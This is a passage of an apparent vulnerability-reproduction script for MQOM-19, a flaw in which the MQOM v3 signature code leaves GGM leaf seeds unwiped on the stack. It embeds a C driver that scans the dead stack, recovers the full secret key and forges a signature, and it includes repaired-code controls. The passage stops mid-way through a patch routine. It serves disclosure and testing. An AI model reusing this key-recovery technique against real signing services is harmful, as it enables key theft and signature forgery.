#!/usr/bin/env python3
"""Reproduce MQOM-19: Bitsliced and reference Rijndael leave GGM leaf-seed
states unwiped on the stack, with Category-1 dead-stack key-recovery witnesses.

The all-36 pins establish source-defect presence only. Live recovery is limited
to seven configurations of the two tested Category-1 CT/OT sets; hardware AES
and Python backends were not evaluated. Dead-store elimination is asserted only
for the tested host GCC -O3 objects.

Checks:
  1. Pins SHA-256 digests across all 36 C directories (18 Reference_Implementation
     + 18 Optimized_Implementation) for rijndael/rijndael_ct64_enc.h,
     rijndael/rijndael_ct64.c, rijndael/rijndael_ref.c,
     rijndael/rijndael_table.c, rijndael/rijndael_common.h,
     rijndael/rijndael_platform.h, blc/seed_commit_impl.h,
     blc/seed_commit_memopt_impl.h, keygen.c, common.h, and all 36 Makefiles.
  2. Verifies source defects:
       - rijndael/rijndael_ct64_enc.h:853-1085 omits rijndael_cleanse on q[8],
         w[16], and w_tmp[8] (even under USE_ENC_CTX_CLEANSING=1, which is off
         by default in Makefile:488-490);
       - rijndael/rijndael_ref.c:316 uses plain memset(state, 0, sizeof(state))
         (and leaves SUB_BYTES_SR / MIX_COLUMNS s[32] unwiped), and
         rijndael/rijndael_table.c:682-690 uses plain memset;
       - blc/seed_commit_impl.h:139-294 (SeedCommit_x2, SeedCommit_x4_x4,
         SeedCommit_x4_ecb) and blc/seed_commit_memopt_impl.h:161-206
         (SeedCommit_x4_ecb) omit mqom_cleanse (currently uncalled dead helpers
         in v3.0.0), and keygen.c:185 uses plain memset(sk, 0, ...).
  3. Verifies via objdump -dr on the tested host GCC rijndael_ref.o (-O3,
     RIJNDAEL_CONSTANT_TIME_REF=1) that this compiler completely
     dead-store-eliminates memset(state, 0, sizeof(state))
     (0 memset relocations across aes128_ref_enc, aes256_ref_enc, and
     rijndael256_ref_enc), whereas replacing it with rijndael_cleanse retains
     rijndael_memset_ptr in all three functions.
  4. Runs live clean-checkout pthread dead-stack key-recovery and fresh-message
     forgery witnesses in tempfile.TemporaryDirectory() under
     FORCE_PLATFORM_REF=1 USE_ENC_CTX_CLEANSING=1 with 0xA5 stack prefill and
     zero sk access during recovery:
       - Unmodified mqom3_cat1_gf16_fast_ct (SIGN_MEMOPT=1,
         BLC_DEFAULT_NO_KEEP_TREES=1, crypto_sign_finalize, and
         RIJNDAEL_CONSTANT_TIME_REF=1 crypto_sign_finalize);
       - Unmodified mqom3_cat1_gf16_fast_ot (SIGN_MEMOPT=1,
         BLC_DEFAULT_NO_KEEP_TREES=1, and crypto_sign_finalize);
       - Controls: prefill-only negative control (0 hits), default
         BLC_KEEP_ALL_TREES_IN_MEMORY Sign_default frame-overwrite control
         (0 hits for e = tau - 1), and rijndael_cleanse-repaired controls for
         ct64 (CT and OT) and rijndael_ref (0 hits, 0 key recovery).

Exit status: 0 PASS, 1 FAIL, 77 SKIP.
"""

from __future__ import annotations

import os
import sys

os.environ["PYTHONDONTWRITEBYTECODE"] = "1"
sys.dont_write_bytecode = True

from concurrent.futures import ThreadPoolExecutor
import hashlib
import json
import shutil
import subprocess
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
PKG = HERE / "submission/submission_package_v3"
C_REF = PKG / "Reference_Implementation"
C_OPT = PKG / "Optimized_Implementation"

CANDIDATE = "MQOM-19"

PINNED_36 = {
    "rijndael/rijndael_ct64_enc.h": "10f3136d200409ec405cab15f4441c0621275641a39739ec314616480d9f7871",
    "rijndael/rijndael_ct64.c": "e753fa8c0154708e2137431ee2cbd506bc98390a1dfa7fdf8cffa63595b50af0",
    "rijndael/rijndael_ref.c": "8da084baef656a114ef972498e15e0a970b22abeb8b5cf5f5bbd666e3d3c0d82",
    "rijndael/rijndael_table.c": "57334c49e51ab5eb2544907c35769124890455744f4905360ddf05ff1cdf0ca5",
    "rijndael/rijndael_common.h": "38dcda7aa415a4e4906e4711727b34071c40dbf81c157a181f0ee5561919be1e",
    "rijndael/rijndael_platform.h": "47d033c1bd8331e2aadef35ed01cfed22d49a0e59bdb0f681e6bac7218401af3",
    "blc/seed_commit_impl.h": "625309fea5559a1cbf15f78a9e1846bf6bb85839a4eeacab5c328e8f402fa903",
    "blc/seed_commit_memopt_impl.h": "f4e0743e277f596aade7178be2ebd93d4d88dde638f60234818a9a7717d54fca",
    "keygen.c": "fa3de73f67dc9a693bd5272fcb708c24480e6e1d265bf0623914aa888e1469d9",
    "common.h": "2d636bfe2a652a5a456b21ad6785b9bbc2cb9cbe2421223c635b818423d77414",
}
PINNED_MAKEFILE_BODY = "cc71f0ae816e1ed074744d6c1e175839867e966e716462991ae893d7ce2abb2e"

DRIVER_C = r"""
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "api.h"
#include "common.h"
#include "fields.h"
#include "sign_pre.h"
#include "seed_commit.h"
#include "seed_expand.h"
#include "sample_challenge_verify.h"
#if MQOM3_PARAM_OT_VARIANT == 1
#include "ggm_tree_large.h"
#else
#include "ggm_tree_small.h"
#include "blc_ct_common.h"
#endif

static uint64_t g_rng = 0x9e3779b97f4a7c15ULL;
int randombytes(unsigned char *x, unsigned long long xlen) {
    for (unsigned long long i = 0; i < xlen; i++) {
        g_rng += 0x9e3779b97f4a7c15ULL;
        uint64_t z = g_rng;
        z = (z ^ (z >> 30)) * 0xbf58476d1ce4e5b9ULL;
        z = (z ^ (z >> 27)) * 0x94d049bb133111ebULL;
        x[i] = (unsigned char)((z ^ (z >> 31)) & 0xffU);
    }
    return 0;
}

/* Self-contained single-block AES-128 decryption used by the blind dead-stack
 * observer under public TweakSalt(sig.salt, SALT_SEL_BLC_{LEFT,RIGHT}, tau-1). */
static const uint8_t aes_sbox[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
};
static const uint8_t aes_inv_sbox[256] = {
    0x52,0x09,0x6a,0xd5,0x30,0x36,0xa5,0x38,0xbf,0x40,0xa3,0x9e,0x81,0xf3,0xd7,0xfb,
    0x7c,0xe3,0x39,0x82,0x9b,0x2f,0xff,0x87,0x34,0x8e,0x43,0x44,0xc4,0xde,0xe9,0xcb,
    0x54,0x7b,0x94,0x32,0xa6,0xc2,0x23,0x3d,0xee,0x4c,0x95,0x0b,0x42,0xfa,0xc3,0x4e,
    0x08,0x2e,0xa1,0x66,0x28,0xd9,0x24,0xb2,0x76,0x5b,0xa2,0x49,0x6d,0x8b,0xd1,0x25,
    0x72,0xf8,0xf6,0x64,0x86,0x68,0x98,0x16,0xd4,0xa4,0x5c,0xcc,0x5d,0x65,0xb6,0x92,
    0x6c,0x70,0x48,0x50,0xfd,0xed,0xb9,0xda,0x5e,0x15,0x46,0x57,0xa7,0x8d,0x9d,0x84,
    0x90,0xd8,0xab,0x00,0x8c,0xbc,0xd3,0x0a,0xf7,0xe4,0x58,0x05,0xb8,0xb3,0x45,0x06,
    0xd0,0x2c,0x1e,0x8f,0xca,0x3f,0x0f,0x02,0xc1,0xaf,0xbd,0x03,0x01,0x13,0x8a,0x6b,
    0x3a,0x91,0x11,0x41,0x4f,0x67,0xdc,0xea,0x97,0xf2,0xcf,0xce,0xf0,0xb4,0xe6,0x73,
    0x96,0xac,0x74,0x22,0xe7,0xad,0x35,0x85,0xe2,0xf9,0x37,0xe8,0x1c,0x75,0xdf,0x6e,
    0x47,0xf1,0x1a,0x71,0x1d,0x29,0xc5,0x89,0x6f,0xb7,0x62,0x0e,0xaa,0x18,0xbe,0x1b,
    0xfc,0x56,0x3e,0x4b,0xc6,0xd2,0x79,0x20,0x9a,0xdb,0xc0,0xfe,0x78,0xcd,0x5a,0xf4,
    0x1f,0xdd,0xa8,0x33,0x88,0x07,0xc7,0x31,0xb1,0x12,0x10,0x59,0x27,0x80,0xec,0x5f,
    0x60,0x51,0x7f,0xa9,0x19,0xb5,0x4a,0x0d,0x2d,0xe5,0x7a,0x9f,0x93,0xc9,0x9c,0xef,
    0xa0,0xe0,0x3b,0x4d,0xae,0x2a,0xf5,0xb0,0xc8,0xeb,0xbb,0x3c,0x83,0x53,0x99,0x61,
    0x17,0x2b,0x04,0x7e,0xba,0x77,0xd6,0x26,0xe1,0x69,0x14,0x63,0x55,0x21,0x0c,0x7d
};
static uint8_t xt(uint8_t x) { return (uint8_t)((x << 1) ^ ((x >> 7) * 0x1b)); }
static uint8_t gm(uint8_t x, uint8_t y) {
    uint8_t r = 0;
    for (int i = 0; i < 8; i++) {
        if (y & 1) r ^= x;
        x = xt(x);
        y >>= 1;
    }
    return r;
}
static void aes128_expand_rk(const uint8_t key[16], uint8_t rk[176]) {
    static const uint8_t rc[10] = {1,2,4,8,16,32,64,128,27,54};
    memcpy(rk, key, 16);
    for (int i = 4; i < 44; i++) {
        uint8_t t[4];
        memcpy(t, &rk[4 * (i - 1)], 4);
        if (i % 4 == 0) {
            uint8_t u = t[0];
            t[0] = aes_sbox[t[1]] ^ rc[i / 4 - 1];
            t[1] = aes_sbox[t[2]];
            t[2] = aes_sbox[t[3]];
            t[3] = aes_sbox[u];
        }
        for (int j = 0; j < 4; j++) {
            rk[4 * i + j] = rk[4 * (i - 4) + j] ^ t[j];
        }
    }
}
static void aes128_dec_rk(const uint8_t rk[176], const uint8_t in[16], uint8_t out[16]) {
    uint8_t s[16], t[16];
    for (int i = 0; i < 16; i++) s[i] = in[i] ^ rk[160 + i];
    for (int r = 9; r >= 1; r--) {
        t[0] = aes_inv_sbox[s[0]];   t[1] = aes_inv_sbox[s[13]];
        t[2] = aes_inv_sbox[s[10]];  t[3] = aes_inv_sbox[s[7]];
        t[4] = aes_inv_sbox[s[4]];   t[5] = aes_inv_sbox[s[1]];
        t[6] = aes_inv_sbox[s[14]];  t[7] = aes_inv_sbox[s[11]];
        t[8] = aes_inv_sbox[s[8]];   t[9] = aes_inv_sbox[s[5]];
        t[10] = aes_inv_sbox[s[2]];  t[11] = aes_inv_sbox[s[15]];
        t[12] = aes_inv_sbox[s[12]]; t[13] = aes_inv_sbox[s[9]];
        t[14] = aes_inv_sbox[s[6]];  t[15] = aes_inv_sbox[s[3]];
        for (int i = 0; i < 16; i++) t[i] ^= rk[16 * r + i];
        for (int c = 0; c < 4; c++) {
            uint8_t a0 = t[4 * c], a1 = t[4 * c + 1], a2 = t[4 * c + 2], a3 = t[4 * c + 3];
            s[4 * c + 0] = gm(a0, 14) ^ gm(a1, 11) ^ gm(a2, 13) ^ gm(a3, 9);
            s[4 * c + 1] = gm(a0, 9)  ^ gm(a1, 14) ^ gm(a2, 11) ^ gm(a3, 13);
            s[4 * c + 2] = gm(a0, 13) ^ gm(a1, 9)  ^ gm(a2, 14) ^ gm(a3, 11);
            s[4 * c + 3] = gm(a0, 11) ^ gm(a1, 13) ^ gm(a2, 9)  ^ gm(a3, 14);
        }
    }
    out[0] = aes_inv_sbox[s[0]] ^ rk[0];    out[1] = aes_inv_sbox[s[13]] ^ rk[1];
    out[2] = aes_inv_sbox[s[10]] ^ rk[2];   out[3] = aes_inv_sbox[s[7]] ^ rk[3];
    out[4] = aes_inv_sbox[s[4]] ^ rk[4];    out[5] = aes_inv_sbox[s[1]] ^ rk[5];
    out[6] = aes_inv_sbox[s[14]] ^ rk[6];   out[7] = aes_inv_sbox[s[11]] ^ rk[7];
    out[8] = aes_inv_sbox[s[8]] ^ rk[8];    out[9] = aes_inv_sbox[s[5]] ^ rk[9];
    out[10] = aes_inv_sbox[s[2]] ^ rk[10];  out[11] = aes_inv_sbox[s[15]] ^ rk[11];
    out[12] = aes_inv_sbox[s[12]] ^ rk[12]; out[13] = aes_inv_sbox[s[9]] ^ rk[13];
    out[14] = aes_inv_sbox[s[6]] ^ rk[14];  out[15] = aes_inv_sbox[s[3]] ^ rk[15];
}

#define SCAN_BYTES (256 * 1024)

typedef struct {
    int mode; /* 0 = prefill-only control, 1 = crypto_sign_signature, 2 = crypto_sign_finalize */
    uint8_t pk[CRYPTO_PUBLICKEYBYTES];
    uint8_t sk[CRYPTO_SECRETKEYBYTES];
    uint8_t presig[MQOM3_PRESIG_SIZE];
    uint8_t sig[CRYPTO_BYTES];
    uint8_t snap[SCAN_BYTES];
} job_t;

__attribute__((noinline))
static void prefill_stack_sentinel(void) {
    volatile uint8_t buf[SCAN_BYTES];
    for (size_t i = 0; i < SCAN_BYTES; i++) {
        buf[i] = 0xA5;
    }
}

__attribute__((noinline))
static void victim_sign_call(job_t *j) {
    unsigned long long siglen = 0;
    const uint8_t msg[24] = "mqom-19 victim message!";
    if (j->mode == 1) {
        if (crypto_sign_signature(j->sig, &siglen, msg, sizeof(msg), j->sk) != 0) {
            exit(20);
        }
    } else if (j->mode == 2) {
        if (crypto_sign_finalize(j->sig, &siglen, msg, sizeof(msg), j->sk, j->presig) != 0) {
            exit(21);
        }
    }
}

__attribute__((noinline))
static void reader_capture_dead_stack(job_t *j) {
    volatile uint8_t probe[SCAN_BYTES];
    for (size_t i = 0; i < SCAN_BYTES; i++) {
        j->snap[i] = probe[i];
    }
}

static void *worker_thread(void *arg) {
    job_t *j = (job_t *)arg;
    prefill_stack_sentinel();
    if (j->mode != 0) {
        victim_sign_call(j);
    }
    /* Wipe sk before reading the dead stack so recovery has zero sk access. */
    mqom_cleanse(j->sk, sizeof(j->sk));
    reader_capture_dead_stack(j);
    return NULL;
}

int main(int argc, char **argv) {
    if (argc < 2) {
        return 2;
    }
    job_t *j = calloc(1, sizeof(*j));
    if (!j) return 3;

    if (strcmp(argv[1], "prep_file") == 0) {
        if (argc < 3) return 2;
        if (crypto_sign_keypair(j->pk, j->sk) != 0) return 4;
        if (crypto_sign_prepare(j->presig, j->sk) != 0) return 5;
        FILE *f = fopen(argv[2], "wb");
        if (!f) return 6;
        fwrite(j->pk, 1, sizeof(j->pk), f);
        fwrite(j->sk, 1, sizeof(j->sk), f);
        fwrite(j->presig, 1, sizeof(j->presig), f);
        fclose(f);
        free(j);
        return 0;
    }

    if (strcmp(argv[1], "forge_check") == 0) {
        if (argc < 3) return 2;
        uint8_t pk_in[CRYPTO_PUBLICKEYBYTES], rec_sk[CRYPTO_SECRETKEYBYTES];
        FILE *f = fopen(argv[2], "rb");
        if (!f) return 6;
        if (fread(pk_in, 1, sizeof(pk_in), f) != sizeof(pk_in)) return 7;
        if (fread(rec_sk, 1, sizeof(rec_sk), f) != sizeof(rec_sk)) return 8;
        fclose(f);
        const uint8_t fmsg[] = "fresh never-signed message forged from dead-stack residue";
        uint8_t sm[sizeof(fmsg) + CRYPTO_BYTES], m_out[sizeof(fmsg) + CRYPTO_BYTES];
        unsigned long long smlen = 0, mlen_out = 0;
        if (crypto_sign(sm, &smlen, fmsg, sizeof(fmsg), rec_sk) != 0) return 9;
        if (crypto_sign_open(m_out, &mlen_out, sm, smlen, pk_in) != 0) return 10;
        if (mlen_out != sizeof(fmsg) || memcmp(m_out, fmsg, sizeof(fmsg)) != 0) return 11;
        free(j);
        return 0;
    }

    int mode = atoi(argv[1]);
    const char *prep_in = (argc >= 3 && strlen(argv[2]) > 0) ? argv[2] : NULL;
    const char *rec_out = (argc >= 4 && strlen(argv[3]) > 0) ? argv[3] : NULL;
    uint8_t true_sk_hash[32] = {0};
    uint8_t true_sk_copy[CRYPTO_SECRETKEYBYTES];

    if (prep_in != NULL) {
        FILE *f = fopen(prep_in, "rb");
        if (!f) return 6;
        if (fread(j->pk, 1, sizeof(j->pk), f) != sizeof(j->pk)) return 7;
        if (fread(j->sk, 1, sizeof(j->sk), f) != sizeof(j->sk)) return 8;
        if (fread(j->presig, 1, sizeof(j->presig), f) != sizeof(j->presig)) return 9;
        fclose(f);
    } else {
        if (crypto_sign_keypair(j->pk, j->sk) != 0) return 4;
        if (mode == 2) {
            if (crypto_sign_prepare(j->presig, j->sk) != 0) return 5;
        } else if (mode == 0) {
            unsigned long long sl = 0;
            const uint8_t msg[24] = "mqom-19 victim message!";
            if (crypto_sign_signature(j->sig, &sl, msg, sizeof(msg), j->sk) != 0) return 5;
        }
    }
    memcpy(true_sk_copy, j->sk, sizeof(true_sk_copy));
    (void)true_sk_hash;

    const size_t stk_sz = 8 * 1024 * 1024;
    void *stk_mem = NULL;
    if (posix_memalign(&stk_mem, 4096, stk_sz) != 0) return 12;
    memset(stk_mem, 0xA5, stk_sz);

    pthread_attr_t attr;
    pthread_attr_init(&attr);
    if (pthread_attr_setstack(&attr, stk_mem, stk_sz) != 0) return 13;
    j->mode = mode;

    pthread_t th;
    if (pthread_create(&th, &attr, worker_thread, j) != 0) return 14;
    pthread_join(th, NULL);
    pthread_attr_destroy(&attr);

    /* Verify worker wiped j->sk before dead-stack capture. */
    for (size_t k = 0; k < sizeof(j->sk); k++) {
        if (j->sk[k] != 0) return 15;
    }

    const uint8_t *sig_id  = &j->sig[0];
    const uint8_t *salt    = &j->sig[32];
    const uint8_t *nonce   = &j->sig[48];
    const uint8_t *opening = &j->sig[52];

    uint16_t i_star[MQOM3_PARAM_TAU];
    grinding_material_t gmat = {0};
    int gpre = 0;
    if (DeriveChallenge(sig_id, nonce, i_star, &gmat, &gpre) != 0) return 16;
    grinding_material_clean(&gmat);

    const uint32_t target_e = MQOM3_PARAM_TAU - 1;
    uint8_t ts0[16], ts1[16], rk0[176], rk1[176];
    TweakSalt(salt, ts0, SALT_SEL_BLC_LEFT, target_e);
    TweakSalt(salt, ts1, SALT_SEL_BLC_RIGHT, target_e);
    aes128_expand_rk(ts0, rk0);
    aes128_expand_rk(ts1, rk1);

    seedcommit_ctx_pub_t sc_pub = {0};
    init_seedcommit_pub(&sc_pub, ts0, ts1);

#if MQOM3_PARAM_OT_VARIANT == 1
    const uint8_t *target_ls_com = opening + (size_t)MQOM3_PARAM_LARGE_GGM_T_OPEN * 16 + (size_t)target_e * 32;
#else
    const uint8_t *target_ls_com = opening + (size_t)target_e * CT_CHUNK_SIZE + CT_CHUNK_LSCOM_OFF;
#endif

    int ts0_hits = 0, ts1_hits = 0;
    uint8_t recovered_lseed[16] = {0};
    for (size_t off = 0; off + 16 <= SCAN_BYTES; off++) {
        uint8_t cand[16], com_chk[32];
        aes128_dec_rk(rk0, &j->snap[off], cand);
        SeedCommit_pub(&sc_pub, cand, com_chk);
        if (memcmp(com_chk, target_ls_com, 32) == 0) {
            memcpy(recovered_lseed, cand, 16);
            ts0_hits++;
        }
        aes128_dec_rk(rk1, &j->snap[off], cand);
        SeedCommit_pub(&sc_pub, cand, com_chk);
        if (memcmp(com_chk, target_ls_com, 32) == 0) {
            memcpy(recovered_lseed, cand, 16);
            ts1_hits++;
        }
    }
    seedcommit_clean_ctx_pub(&sc_pub);

    int sk_exact = 0, forge_ok = 0;
    if (ts0_hits > 0 || ts1_hits > 0) {
        uint8_t rec_x[32] = {0};
#if MQOM3_PARAM_OT_VARIANT == 1
        uint32_t hidden_idxs[MQOM3_PARAM_TAU];
        for (uint32_t e = 0; e < MQOM3_PARAM_TAU; e++) {
            hidden_idxs[e] = MQOM3_PARAM_TAU * (uint32_t)i_star[e] + e;
        }
        uint8_t (*lseed_all)[16] = calloc((size_t)MQOM3_PARAM_TAU * MQOM3_PARAM_NB_EVALS, 16);
        if (!lseed_all) return 17;
        if (LargeGGMTree_PartiallyExpand(salt, opening, hidden_idxs, lseed_all) != 0) return 18;
        memcpy(lseed_all[MQOM3_PARAM_TAU * i_star[target_e] + target_e], recovered_lseed, 16);
        uint8_t acc_x[32] = {0};
        for (uint32_t i = 0; i < MQOM3_PARAM_NB_EVALS; i++) {
            uint8_t bx[32];
            SeedExpand_pub(salt, target_e, lseed_all[MQOM3_PARAM_TAU * i + target_e], 32, bx, NULL);
            for (int k = 0; k < 32; k++) acc_x[k] ^= bx[k];
        }
        const uint8_t *dx = opening + (size_t)MQOM3_PARAM_LARGE_GGM_T_OPEN * 16
                          + (size_t)MQOM3_PARAM_TAU * 32 + (size_t)target_e * 32;
        for (int k = 0; k < 32; k++) rec_x[k] = dx[k] ^ acc_x[k];
        free(lseed_all);
#else
        uint8_t lseed[MQOM3_PARAM_NB_EVALS][16];
        const uint8_t *path_e = opening + (size_t)target_e * CT_CHUNK_SIZE;
        const uint8_t *pdelta_e = path_e + CT_CHUNK_PDELTA_OFF;
        if (SmallGGMTree_PartiallyExpand(salt, (const uint8_t (*)[16])path_e, target_e, i_star[target_e], lseed) != 0) {
            return 18;
        }
        memcpy(lseed[i_star[target_e]], recovered_lseed, 16);
        uint8_t acc_tail[16] = {0};
        for (uint32_t i = 0; i < MQOM3_PARAM_NB_EVALS; i++) {
            for (int k = 0; k < 16; k++) rec_x[k] ^= lseed[i][k];
            uint8_t btail[16];
            SeedExpand_pub(salt, target_e, lseed[i], 16, btail, NULL);
            for (int k = 0; k < 16; k++) acc_tail[k] ^= btail[k];
        }
        for (int k = 0; k < 16; k++) rec_x[16 + k] = pdelta_e[k] ^ acc_tail[k];
#endif
        uint8_t rec_sk[CRYPTO_SECRETKEYBYTES];
        memcpy(rec_sk, j->pk, CRYPTO_PUBLICKEYBYTES);
        memcpy(rec_sk + CRYPTO_PUBLICKEYBYTES, rec_x, 32);
        sk_exact = (memcmp(rec_sk, true_sk_copy, CRYPTO_SECRETKEYBYTES) == 0);

        if (rec_out != NULL) {
            FILE *fo = fopen(rec_out, "wb");
            if (!fo) return 19;
            fwrite(j->pk, 1, sizeof(j->pk), fo);
            fwrite(rec_sk, 1, sizeof(rec_sk), fo);
            fclose(fo);
        } else {
            const uint8_t fmsg[] = "fresh never-signed message forged from dead-stack residue";
            uint8_t sm[sizeof(fmsg) + CRYPTO_BYTES], m_out[sizeof(fmsg) + CRYPTO_BYTES];
            unsigned long long smlen = 0, mlen_out = 0;
            if (crypto_sign(sm, &smlen, fmsg, sizeof(fmsg), rec_sk) == 0 &&
                crypto_sign_open(m_out, &mlen_out, sm, smlen, j->pk) == 0 &&
                mlen_out == sizeof(fmsg) && memcmp(m_out, fmsg, sizeof(fmsg)) == 0) {
                forge_ok = 1;
            }
        }
    }

    printf("{\"ts0_hits\": %d, \"ts1_hits\": %d, \"sk_exact\": %d, \"forge_ok\": %d}\n",
           ts0_hits, ts1_hits, sk_exact, forge_ok);
    free(stk_mem);
    free(j);
    return 0;
}
"""


def skip(msg: str) -> None:
    print(f"SKIP [{CANDIDATE}]: {msg}")
    sys.exit(77)


def fail(msg: str) -> None:
    print(f"FAIL [{CANDIDATE}]: {msg}")
    sys.exit(1)


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def verify_pinned_sources() -> None:
    if not C_REF.is_dir() or not C_OPT.is_dir():
        skip("missing Reference_Implementation or Optimized_Implementation tree")

    ref_dirs = sorted(p.name for p in C_REF.iterdir() if p.is_dir())
    opt_dirs = sorted(p.name for p in C_OPT.iterdir() if p.is_dir())
    if len(ref_dirs) != 18 or ref_dirs != opt_dirs:
        fail("expected 18 matching Reference/Optimized directories")

    for base in (C_REF, C_OPT):
        for d in ref_dirs:
            for rel, expected in PINNED_36.items():
                actual = sha256_bytes((base / d / rel).read_bytes())
                if actual != expected:
                    fail(f"{base.name}/{d}/{rel}: SHA-256 {actual} != {expected}")
            mk_lines = (base / d / "Makefile").read_bytes().splitlines(keepends=True)
            variant = d.removeprefix("mqom3_")
            if mk_lines[0] != f"MQOM3_VARIANT = {variant}\n".encode():
                fail(f"{base.name}/{d}/Makefile: unexpected line 1")
            if sha256_bytes(b"".join(mk_lines[1:])) != PINNED_MAKEFILE_BODY:
                fail(f"{base.name}/{d}/Makefile: body SHA-256 mismatch")

    rep = C_REF / "mqom3_cat1_gf16_fast_ct"
    ct64_txt = (rep / "rijndael/rijndael_ct64_enc.h").read_text()
    if "rijndael_cleanse" in ct64_txt or "mqom_cleanse" in ct64_txt:
        fail("rijndael_ct64_enc.h unexpectedly contains cleanse calls")

    ref_lines = (rep / "rijndael/rijndael_ref.c").read_text().splitlines()
    if "memset(state, 0, sizeof(state));" not in ref_lines[315]:
        fail(f"rijndael_ref.c:316 anchor mismatch: {ref_lines[315]}")

    tbl_snippet = "\n".join((rep / "rijndael/rijndael_table.c").read_text().splitlines()[681:690])
    if "memset(&X0, 0, sizeof(X0));" not in tbl_snippet or "memset(&Y7, 0, sizeof(Y7));" not in tbl_snippet:
        fail("rijndael_table.c:682-690 anchor mismatch")

    kg_lines = (rep / "keygen.c").read_text().splitlines()
    if "memset(sk, 0, MQOM3_SK_SIZE);" not in kg_lines[184]:
        fail(f"keygen.c:185 anchor mismatch: {kg_lines[184]}")

    mk_lines = (rep / "Makefile").read_text().splitlines()
    mk_cleansing = "\n".join(mk_lines[487:490])
    if "ifeq ($(USE_ENC_CTX_CLEANSING),1)" not in mk_cleansing:
        fail("Makefile:488-490 USE_ENC_CTX_CLEANSING anchor mismatch")

    # Verify SeedCommit_x2 / SeedCommit_x4_x4 / SeedCommit_x4_ecb lack mqom_cleanse and are uncalled
    sc_txt = (rep / "blc/seed_commit_impl.h").read_text().splitlines()
    if "mqom_cleanse" in "\n".join(sc_txt[138:295]):
        fail("seed_commit_impl.h:139-294 unexpectedly contains mqom_cleanse")
    scm_txt = (rep / "blc/seed_commit_memopt_impl.h").read_text().splitlines()
    if "mqom_cleanse" in "\n".join(scm_txt[160:206]):
        fail("seed_commit_memopt_impl.h:161-206 unexpectedly contains mqom_cleanse")
    for sym in ("SeedCommit_x2", "SeedCommit_x4_x4", "SeedCommit_x4_ecb"):
        ext_callers = []
        for p in sorted(rep.rglob("*")):
            if p.is_file() and p.suffix in (".c", ".h") and not p.name.startswith("seed_commit"):
                if sym in p.read_text(errors="replace"):
                    ext_callers.append(str(p.relative_to(rep)))
        if ext_callers:
            fail(f"{sym} expected to have 0 external callers, found {ext_callers}")


def check_host_prereqs() -> None:
    for tool in ("gcc", "make", "objdump"):
        if shutil.which(tool) is None:
            skip(f"missing required tool: {tool}")
    with tempfile.TemporaryDirectory(prefix="mqom19_probe_") as tmp:
        c_file = Path(tmp) / "p.c"
        c_file.write_text("#include <pthread.h>\nvoid *f(void *x){return x;}\nint main(void){pthread_t t;pthread_create(&t,0,f,0);pthread_join(t,0);return 0;}\n")
        res = subprocess.run(["gcc", "-O2", str(c_file), "-lpthread", "-o", str(Path(tmp) / "p")], capture_output=True, text=True)
        if res.returncode != 0:
            skip("gcc POSIX pthread compilation unavailable")


def apply_ct64_fix(work_dir: Path) -> None:
    p = work_dir / "rijndael/rijndael_ct64_enc.h"
    txt = p.read_text()
    txt = txt.replace(
        "    uint64_t comp_skey[120];\\\n    /* The bitsliced states */\\\n    uint64_t q[8] = { 0 };\\\n    rijndael_type rtype_;\\\n    uint32_t w[16] = { 0 };\\",
        "    uint64_t comp_skey[120];\\\n    /* The bitsliced states */\\\n    uint64_t q[8] = { 0 };\\\n    rijndael_type rtype_;\\\n    uint32_t w[16] = { 0 };\\\n    uint32_t w_tmp[8] = { 0 };\\",
    )
    txt = txt.replace(
        "    const uint64_t *comp_skey; \\\n    /* The bitsliced states */\\\n    uint64_t q[8] = { 0 };\\\n    rijndael_type rtype_;\\\n    uint32_t w[16] = { 0 };\\",
        "    const uint64_t *comp_skey; \\\n    /* The bitsliced states */\\\n    uint64_t q[8] = { 0 };\\\n    rijndael_type rtype_;\\\n    uint32_t w[16] = { 0 };\\\n    uint32_t w_tmp[8] = { 0 };\\",
    )
    txt = txt.replace("        uint32_t w_tmp[8];\\\n", "")
    old_tail = (
        "        if(cipherText4 != NULL){\\\n"
        "            br_aes_ct64_interleave_out(w3, *q3, *q7);\\\n"
        "            br_range_enc32le(cipherText4, w3, 4);\\\n"
        "        }\\\n"
